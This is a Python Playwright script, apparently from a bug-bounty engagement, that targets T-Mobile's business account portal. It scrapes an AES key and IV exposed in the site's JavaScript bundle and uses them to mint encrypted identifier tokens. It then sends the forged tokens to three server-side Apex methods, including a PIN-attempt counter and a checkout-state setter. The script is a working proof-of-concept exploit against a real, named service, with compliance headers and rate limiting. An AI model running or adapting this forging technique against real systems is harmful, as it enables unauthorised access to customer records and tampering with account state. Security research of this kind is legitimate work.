import json,time,re,hashlib,base64,html as htmlmod,os,urllib.parse
from cryptography.hazmat.primitives.ciphers import Cipher,algorithms,modes
from cryptography.hazmat.primitives import padding
from playwright.sync_api import sync_playwright
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36'
BB='BugCrowd-uhudsavasindankacanokcu2'
EXPECTED_KEY='0df75345710c57cde3eea1e3c52c358db693eda868ed7313e9310ceb0ea0e001'
EXPECTED_IV='129150b3c27439d571bea7df407698d00f46de4b21d7f9cfd425c8e458ad8305'
ART='artifacts/f1'; os.makedirs(ART,exist_ok=True)
out={'generated':time.strftime('%Y-%m-%dT%H:%M:%SZ',time.gmtime()),'compliance':{'header':'X-Bug-Bounty: '+BB,'pacing_seconds':0.25,'max_rps':4,'target':'account.business.t-mobile.com','synthetic_plaintext':'0Q0000000000000'},'capture':{},'key_iv':{},'calls':[],'summary':{}}
count={'sent':0,'last':0.0}
def pace():
    dt=time.time()-count['last']
    if dt<0.25: time.sleep(0.25-dt)
    count['last']=time.time()
def mint(key_str,iv_str,plaintext):
    key=key_str.encode(); iv=iv_str.encode()
    p=padding.PKCS7(128).padder(); data=p.update(plaintext.encode())+p.finalize()
    enc=Cipher(algorithms.AES(key),modes.CBC(iv)).encryptor(); ct=enc.update(data)+enc.finalize()
    return base64.b64encode(ct).decode()
def scope_url(url):
    sp=urllib.parse.urlsplit(url); host=(sp.hostname or '').lower()
    return host=='account.business.t-mobile.com' and '/self-service-' not in (sp.path or '')
print('=== F1 LIVENESS CHECK ===',flush=True)
with sync_playwright() as pw:
    br=pw.chromium.launch(headless=True,args=['--disable-blink-features=AutomationControlled','--no-sandbox','--disable-dev-shm-usage'])
    ctx=br.new_context(user_agent=UA,locale='en-US',viewport={'width':1280,'height':900})
    ctx.set_extra_http_headers({'X-Bug-Bounty':BB})
    def route(r):
        req=r.request; url=req.url; rt=req.resource_type
        if rt=='document' and url.startswith('https://account.business.t-mobile.com/s/order-checkout') and scope_url(url):
            pace(); count['sent']+=1
            try: r.continue_(headers={**req.headers,'x-bug-bounty':BB})
            except Exception:
                try: r.continue_()
                except Exception: pass
            return
        try: r.abort()
        except Exception: pass
    ctx.route('**/*',route)
    page=ctx.new_page()
    resp=page.goto('https://account.business.t-mobile.com/s/order-checkout',wait_until='domcontentloaded',timeout=45000)
    html=resp.text() if resp else ''
    out['capture']['shell']={'status':resp.status if resp else 0,'url':page.url,'html_len':len(html),'html_sha256':hashlib.sha256(html.encode()).hexdigest(),'title':page.title()}
    print('NAV',json.dumps(out['capture']['shell']),flush=True)
    m=re.search(r'<script[^>]+src="([^"]*bootstrap\.js[^"]*)"',html,re.I)
    if not m:
        print('NO_BOOTSTRAP_SCRIPT',flush=True); raise SystemExit(1)
    bsrc=htmlmod.unescape(m.group(1))
    boot_url='https://account.business.t-mobile.com'+bsrc if bsrc.startswith('/') else bsrc
    pace(); count['sent']+=1
    rboot=ctx.request.get(boot_url,headers={'X-Bug-Bounty':BB,'Referer':'https://account.business.t-mobile.com/s/order-checkout','User-Agent':UA,'Accept':'*/*'},timeout=30000)
    boot=rboot.text(); boot_status=rboot.status
    out['capture']['bootstrap']={'status':boot_status,'len':len(boot),'sha256':hashlib.sha256(boot.encode()).hexdigest(),'url_path':bsrc[:180]}
    print('BOOT_FETCH',json.dumps(out['capture']['bootstrap']),flush=True)
    marker='Object.assign(window.Aura.appBootstrap,'; i=boot.find(marker); s0=boot.find('{',i+len(marker)-1)
    d=0;q=False;e=False;end=-1
    for j in range(s0,len(boot)):
        c=boot[j]
        if q:
            if e: e=False
            elif c=='\\': e=True
            elif c=='"': q=False
            continue
        if c=='"': q=True
        elif c=='{': d+=1
        elif c=='}':
            d-=1
            if d==0: end=j; break
    bs=json.loads(boot[s0:end+1])
    rinit=[c for c in bs['data']['components'] if c.get('componentDef',{}).get('descriptor')=='markup://siteforce:routerInitializer'][0]
    route_info=rinit['model']['routes']['/order-checkout']
    site=next(x['values'] for x in bs['context']['globalValueProviders'] if x.get('type')=='$Site')
    descriptor=f"sitelayout://siteforce-generatedpage-{route_info.get('view_uuid')}.c{site.get('publishedChangelistNum')}"
    vc={'viewId':route_info.get('id'),'routeType':route_info.get('event'),'themeLayoutType':route_info.get('themeLayoutType'),'params':{'viewid':route_info.get('view_uuid'),'view_uddid':route_info.get('view_uddid'),'audience_name':route_info.get('audience_name'),'picasso_id':route_info.get('id'),'routeId':route_info.get('id')},'hasAudienceTargetedComponents':False,'hasAttrVaringCmps':False,'hasHiddenComponents':False,'pageLoadType':'STANDARD_PAGE_CONTENT','includeLayout':True}
    dca={'_pl':{'_cn':descriptor,'_vc':vc,'_bsi':site.get('brandingSetId'),'_pcn':site.get('publishedChangelistNum'),'_ff':'DESKTOP'}}
    base='https://account.business.t-mobile.com'+site.get('pageLoaderCmpDefBaseUri')
    sep='&' if '?' in base else '?'
    bundle_url=base+sep+'_def='+urllib.parse.quote(descriptor,safe='')+'&_dca='+urllib.parse.quote(json.dumps(dca,separators=(',',':')),safe='')
    pace(); count['sent']+=1
    rbun=ctx.request.get(bundle_url,headers={'X-Bug-Bounty':BB,'Referer':'https://account.business.t-mobile.com/s/order-checkout','User-Agent':UA,'Accept':'*/*'},timeout=90000)
    bbody=rbun.body(); btxt=bbody.decode('utf-8','replace'); bstatus=rbun.status
    out['capture']['bundle']={'status':bstatus,'len_bytes':len(bbody),'len_chars':len(btxt),'sha256':hashlib.sha256(bbody).hexdigest(),'descriptor':descriptor,'url_base':site.get('pageLoaderCmpDefBaseUri')}
    print('BUNDLE_FETCH',json.dumps(out['capture']['bundle']),flush=True)
    mk=re.search(r'"Key":"([^"]+)"',btxt); mi=re.search(r'"SharedIV":"([^"]+)"',btxt)
    key_str=mk.group(1) if mk else None; iv_str=mi.group(1) if mi else None
    key_sha=hashlib.sha256(key_str.encode()).hexdigest() if key_str else None
    iv_sha=hashlib.sha256(iv_str.encode()).hexdigest() if iv_str else None
    out['key_iv']={'key_len':len(key_str) if key_str else 0,'iv_len':len(iv_str) if iv_str else 0,'key_sha256':key_sha,'iv_sha256':iv_sha,'key_match':key_sha==EXPECTED_KEY,'iv_match':iv_sha==EXPECTED_IV,'Key_count':btxt.count('"Key"'),'SharedIV_count':btxt.count('"SharedIV"')}
    print('KEY_IV',json.dumps(out['key_iv']),flush=True)
    if not (key_str and iv_str):
        print('KEY_IV_NOT_FOUND',flush=True); raise SystemExit(1)
    minted=mint(key_str,iv_str,'0Q0000000000000')
    out['mint']={'plaintext':'0Q0000000000000','token_len':len(minted),'token_sha256':hashlib.sha256(minted.encode()).hexdigest()}
    print('MINT',json.dumps(out['mint']),flush=True)
    actx={'mode':bs['context'].get('mode'),'fwuid':bs['context'].get('fwuid'),'app':bs['context'].get('app'),'loaded':bs['context'].get('loaded'),'dn':[],'globals':{},'uad':True}
    calls=[
      ('checkIfCheckoutLinkExpired','Tfb_DigitalCheckoutHomeController','checkIfCheckoutLinkExpired','cartId'),
      ('setCheckoutEmailOpenDate','Tfb_DigitalCheckoutHomeController','setCheckoutEmailOpenDate','cartId'),
      ('getInvalidPINCount','TfB_BANPinController','getInvalidPINCount','encryptedQuoteId'),
    ]
    for label,cls,meth,param in calls:
        pace(); count['sent']+=1
        msg={'actions':[{'id':'1;a','descriptor':'aura://ApexActionController/ACTION$execute','callingDescriptor':'markup://c:checkIfUserExsist','params':{'namespace':'','classname':cls,'method':meth,'params':{param:minted},'cacheable':False,'isContinuation':False}}]}
        body=urllib.parse.urlencode({'message':json.dumps(msg,separators=(',',':')),'aura.context':json.dumps(actx,separators=(',',':')),'aura.pageURI':'/s/order-checkout','aura.token':'null'})
        try:
            r=ctx.request.post('https://account.business.t-mobile.com/s/sfsites/aura?r=1&aura.ApexAction.execute=1',headers={'X-Bug-Bounty':BB,'Content-Type':'application/x-www-form-urlencoded; charset=UTF-8','Referer':'https://account.business.t-mobile.com/s/order-checkout','Origin':'https://account.business.t-mobile.com','User-Agent':UA},data=body,timeout=30000)
            status=r.status; raw=r.text()
            parsed=None; a=None
            try:
                parsed=json.loads(raw[raw.find('{'):raw.rfind('}')+1]); a=(parsed.get('actions') or [None])[0]
            except Exception: pass
            rec={'label':label,'class':cls,'method':meth,'param':param,'status':status,'state':a.get('state') if a else None,'error':a.get('error') if a else None,'rv':a.get('returnValue') if a else None,'raw':raw}
        except Exception as ex:
            rec={'label':label,'class':cls,'method':meth,'param':param,'status':0,'err':str(ex)[:240]}
        out['calls'].append(rec)
        print('F1_CALL',json.dumps(rec,ensure_ascii=False)[:3000],flush=True)
    br.close()
out['summary']={'target_requests':count['sent'],'key_rotation':not (out['key_iv'].get('key_match') and out['key_iv'].get('iv_match')),'all_http_200':all(c.get('status')==200 for c in out['calls']),'all_no_rows':all(c.get('state')=='ERROR' and any((isinstance(e,dict) and e.get('message')=='List has no rows for assignment to SObject') for e in (c.get('error') or [])) for c in out['calls']),'halted':False}
print('F1_SUMMARY',json.dumps(out['summary'],ensure_ascii=False),flush=True)
json.dump(out,open(ART+'/f1_liveness.json','w'),ensure_ascii=False,indent=1)
print('TOTAL_TARGET_REQUESTS',count['sent'],flush=True)
print('EXIT_OK',flush=True)
